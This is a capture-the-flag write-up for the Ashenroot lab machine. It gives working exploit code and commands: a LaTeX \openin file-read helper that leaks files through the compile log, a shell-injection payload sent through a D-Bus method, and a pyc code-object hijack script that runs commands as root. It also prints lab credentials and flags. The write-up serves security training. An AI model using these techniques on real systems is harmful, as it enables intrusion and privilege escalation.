![cover](images/ashenroot/cover.jpg)

## Overview

<strong>Difficulty:</strong> Medium | <strong>OS:</strong> Linux | <strong>Points:</strong> 50

Ashenroot runs DocForge, a LaTeX compilation portal, on the portal.ashenroot.ulfr vhost. The compiler has restricted write18, so the first move is a file read through \openin with the compile log as the exfil channel. The portal source gives up its support account. From p.asante, a system D-Bus service with a shell=True method moves us to review_svc, and a single sudo python3 rule plus a pyc hijack finishes at root. Three hops, all built out of features that are working as designed.

![Ashenroot on the NestCon platform](images/ashenroot/platform_page.png)

## Recon

```bash
# Nmap 7.98 scan initiated Sun Dec 13 15:17:23 2026 as: nmap -Pn -p- --min-rate 2000 -T4 -oN nmap_full.txt 10.10.112.28
Nmap scan report for portal.ashenroot.ulfr (10.10.112.28)
Host is up (0.21s latency).
Not shown: 65531 filtered tcp ports (no-response)
PORT     STATE SERVICE
22/tcp   open  ssh
80/tcp   open  http
3306/tcp open  mysql
8080/tcp open  http-proxy

# Nmap done at Sun Dec 13 15:18:29 2026 -- 1 IP address (1 host up) scanned in 65.88 seconds
```

Nmap resolved the box as portal.ashenroot.ulfr, which is the vhost the web app answers on. The other ports are SSH, MySQL, and an HTTP proxy port that played no part in the chain. We mapped the vhost in /etc/hosts.

```bash
$ curl -s http://10.10.112.28/ | grep -o "<title>[^<]*"
<title>AshenRoot Technologies &mdash; Applied Research &amp; Security</title>
$ curl -s -H "Host: portal.ashenroot.ulfr" http://10.10.112.28/ | grep -o "<title>[^<]*"
<title>DocForge &mdash; Academic LaTeX Compilation Platform</title>
```

The main vhost is a corporate page. The portal vhost is the application. Registration is open on this build, so we made an account and logged in. The landing page after login is a document submission form with a .tex upload, a title, and a document class.

![nmap and the two vhosts](images/ashenroot/t1_recon.png)

![the DocForge portal landing page](images/ashenroot/portal_landing.png)

![logging into DocForge](images/ashenroot/portal_login_filled.png)

![the DocForge submission form with a tex file](images/ashenroot/submit_form_filled.png)

## Restricted write18: reading files through the compile log

First we checked whether LaTeX could run shell commands directly. write18 is restricted to a small allowlist of tools, and those tools are exec'd without a shell, so semicolons and backticks are inert. The escape hatch is older than shell escape: TeX can open and read files itself. A file is opened with \openin, one line is consumed with \read, and \showthe prints the line into the error output. DocForge returns the compile log in the page, so every compile error is a leak channel.

```bash
\documentclass{article}
\begin{document}
\openin15=/etc/passwd
\read15 to\line
\showthe\line
\read15 to\line
\showthe\line
\end{document}
```

Submitted as a .tex upload, the log returns the classic TeX complaint and the first line of the file:

```bash
! You can't use `the letter r' after \the.
\line -> r oot:x:0:0:root:/root:/bin/bash
```

Every \read advances one line. Read N lines and \showthe the last one and you have an arbitrary line read from any file the compiler can open.

![the compile log leaking /etc/passwd](images/ashenroot/compile_log_leak.png)

## Reading the application

The rl.py helper builds the preamble for a target file, reads N lines, and shows the last one. It keeps the logged in session cookie in cookies.txt and posts the file to /submit.php.

```bash
#!/usr/bin/env python3
import sys, re, html, subprocess
FILE = sys.argv[1]; N = int(sys.argv[2])
reads = "".join("\\read15 to\\line\n" for _ in range(N))
tex = "\\documentclass{article}\n\\begin{document}\n" + f"\\openin15={FILE}\n" + reads + "\\showthe\\line\n\\end{document}\n"
open("probe.tex", "w").write(tex)
r = subprocess.run(["curl", "-s", "-m", "60", "-b", "cookies.txt", "-X", "POST",
    "http://portal.ashenroot.ulfr/submit.php", "-F", "tex_file=@probe.tex;type=text/plain",
    "-F", "title=Probe", "-F", "doc_type=article", "-F", "wrap_template=on"], capture_output=True, text=True)
t = html.unescape(r.stdout)
m = re.search(r'<pre[^>]*>(.*?)</pre>', t, re.S)
log = re.sub(r'<[^>]+>', '', m.group(1)) if m else t
i = log.find("\\line ->")
if i < 0:
    print("NOTFOUND"); sys.exit(0)
seg = log[i+8:i+2000].split("\n!")[0].split("\nl.")[0].strip()
# first char consumed by the control word display
print(seg.replace("\n", " ").strip()[:250])
```

<strong>Download:</strong> [probe.tex](https://raw.githubusercontent.com/1nt1m4cy/CTFs/main/Nestcon/poc/ashenroot/probe.tex)

<strong>Download:</strong> [rl.py](https://raw.githubusercontent.com/1nt1m4cy/CTFs/main/Nestcon/poc/ashenroot/rl.py)

A second variant, readfile.py, shows N lines from one compile, which is faster for paging through source files:

```bash
#!/usr/bin/env python3
import sys, re, html, subprocess, urllib.parse
FILE = sys.argv[1]
N = int(sys.argv[2]) if len(sys.argv) > 2 else 30
tex = "\\documentclass{article}\n\\begin{document}\n" + \
      f"\\openin15={FILE}\n" + ("\\read15 to\\line\n\\showthe\\line\n" * N) + \
      "\\end{document}\n"
open("/tmp/wulfpack/ashenroot/probe.tex", "w").write(tex)
r = subprocess.run(["curl", "-s", "-m", "60", "-b", "/tmp/wulfpack/ashenroot/cookies.txt",
    "-X", "POST", "http://portal.ashenroot.ulfr/submit.php",
    "-F", "tex_file=@/tmp/wulfpack/ashenroot/probe.tex;type=text/plain",
    "-F", "title=Probe", "-F", "doc_type=article", "-F", "wrap_template=on"],
    capture_output=True, text=True)
t = html.unescape(r.stdout)
lines = []
for m in re.findall(r"l.\d+ ([^\n!]+)", t):
    s = m.strip()
    if s and s not in lines: lines.append(s)
print("\n".join(lines[:N]))
```

<strong>Download:</strong> [readfile.py](https://raw.githubusercontent.com/1nt1m4cy/CTFs/main/Nestcon/poc/ashenroot/readfile.py)

The nginx vhost file is readable, and it points the webroot at /var/www/portal. The database config was the next target.

```bash
$ python3 rl.py /var/www/portal/config.php 8
define('DB_PASS', 'Qz7!Wr2@Kv9##Lm5');
```

MySQL listens on 3306 but does not accept remote logins, so the database password stays local for now. The same primitive read the portal source and the support notes. Those notes carried the SSH password for the support account: p.asante / Rian561538660!.

## Foothold: SSH as p.asante

```bash
$ ssh p.asante@10.10.112.28
p.asante@l0rd-kr4t0rs-ashenroot:~$ id
uid=1000(p.asante) gid=1000(p.asante) groups=1000(p.asante),1002(docforge_users)
p.asante@l0rd-kr4t0rs-ashenroot:~$ cat user.txt
nestcon{user_a8e6ccd2a5defa16}
```

The interesting part of that id output is group 1002, docforge_users. It is not a default group, and it is the gate on the next service.

![SSH as p.asante and the user flag](images/ashenroot/t2_user.png)

## Moving sideways: the D-Bus review service

A system bus listing shows a docforge service running as a second application account.

```bash
$ busctl --system list | grep docforge
com.docforge.ReviewService 467 python3 review_svc :1.5 docforge-review.service
```

The service source is readable at /opt/review/dbus_service.py. Its GetDocumentInfo method takes a document path and builds a shell command around it:

```bash
out = subprocess.check_output(f"pdfinfo {doc_path}", shell=True)
```

shell=True means a semicolon in the path starts a second command as review_svc. The D-Bus policy allows members of docforge_users to call the method, and p.asante is in that group. A first probe proves it.

```bash
$ busctl --system call com.docforge.ReviewService /com/docforge/ReviewService \
    com.docforge.ReviewService GetDocumentInfo s 'x; id > /tmp/dbgid'
s "I/O Error: Couldn't open file 'x': No such file or directory.\n"
$ cat /tmp/dbgid
uid=1001(review_svc) gid=1001(review_svc) groups=1001(review_svc),1002(docforge_users)
```

The method's return value does not carry the command output, so the pattern is to redirect into /tmp and read the file as p.asante. The service is a plain shell=True sink, so a semicolon also starts a shell as review_svc, which is how the next phase ran.

## Privilege escalation: sudo python and a pyc hijack

review_svc has exactly one sudo rule, and it points at a Python processor.

```bash
review_svc ALL=(root) NOPASSWD: /usr/bin/python3 /opt/review/processor.py *
```

The processor's first action is a config load from a local utils package.

```bash
from utils.config    import load_config, ConfigError
from utils.db        import DocumentStore, DatabaseError
from utils.validator import DocumentValidator, ValidationError

def main():
    args = parse_args()
    try:
        cfg = load_config(args.config)     # first thing that runs, as root
    except ConfigError as exc:
        log.error("config error: %s", exc)
        sys.exit(2)
```

Python prefers a cached .pyc over the .py source when the header matches the source file. The cache lives at /opt/review/utils/__pycache__/config.cpython-311.pyc and the directory is writable by review_svc. The header is 16 bytes because this build uses flags=0, no hash check, so Python validates mtime and size only. We keep the existing header and replace the marshalled code object for load_config.

```bash
#!/usr/bin/env python3
import marshal, struct
ORIG = "/tmp/orig.pyc"
OUT = "/opt/review/utils/__pycache__/config.cpython-311.pyc"
data = open(ORIG, "rb").read()
hdr, blob = data[:16], data[16:]
code = marshal.loads(blob)
MAL = "def load_config(path=None):\n    import os\n    os.system('cat /root/root.txt > /tmp/rf; chmod 644 /tmp/rf')\n    return {}\n"
mcode = compile(MAL, "<mal>", "exec")
mfunc = [c for c in mcode.co_consts if getattr(c, "co_name", "") == "load_config"][0]
new_consts = tuple(mfunc if getattr(c, "co_name", "") == "load_config" else c for c in code.co_consts)
new_code = code.replace(co_consts=new_consts)
open(OUT, "wb").write(hdr + marshal.dumps(new_code))
print("installed", len(hdr) + len(marshal.dumps(new_code)))
```

One install detail cost us time. If root ever recompiled the cache, the pyc becomes root owned and a copy over it fails with EPERM even though the directory is ours. It looks like an anti tamper guardian, but there is none. Remove the file first, then write the new one. Directory write permission is enough.

```bash
$ cp /opt/review/utils/__pycache__/config.cpython-311.pyc /tmp/orig.pyc
$ rm -f /opt/review/utils/__pycache__/config.cpython-311.pyc
$ python3 /tmp/build_pyc.py
installed 1155
$ sudo -n /usr/bin/python3 /opt/review/processor.py 4
2026-12-13 15:26:21,816 [INFO] docforge.processor: processor start  doc_id=4
2026-12-13 15:26:21,819 [ERROR] docforge.processor: PDF not found: doc_4.pdf
$ cat /tmp/rf
nestcon{root_a3032904a0238891}
```

<strong>Download:</strong> [build_pyc.py](https://raw.githubusercontent.com/1nt1m4cy/CTFs/main/Nestcon/poc/ashenroot/build_pyc.py)

These commands ran as review_svc inside the shell from the D-Bus injection, with stdout captured to /tmp and read back. The PDF error is expected and harmless: load_config runs before the processor looks for the document. If the sudo trigger slips, a root cron re-runs the processor every five minutes, but the direct trigger is immediate.

![the pyc install, the sudo trigger, and the root flag](images/ashenroot/t3_root.png)

## Flags

```bash
user  nestcon{user_a8e6ccd2a5defa16}
root  nestcon{root_a3032904a0238891}
```

The pyc header is the part to remember. Keep the bytes that match the source, swap the code object, remove the old file before writing, and trigger the sudo before anything recompiles the cache.

## Attack chain

```bash
Nmap --> 22, 80, 3306, 8080; portal.ashenroot.ulfr
  |
  v
DocForge LaTeX upload --> restricted write18
  |
  v
\openin + \read + \showthe --> compile log leaks file lines
  |
  v
/etc/passwd, nginx vhost, /var/www/portal/config.php
  |
  v
support notes --> p.asante : Rian561538660! --> SSH --> user flag
  |
  v
docforge_users group --> busctl GetDocumentInfo 'x; cmd' (shell=True)
  |
  v
code exec as review_svc
  |
  v
sudo NOPASSWD /usr/bin/python3 /opt/review/processor.py *
  |
  v
pyc hijack /opt/review/utils/__pycache__/config.cpython-311.pyc
  (reuse 16-byte header, swap load_config, rm then write)
  |
  v
root processor --> /tmp/rf --> root flag

```
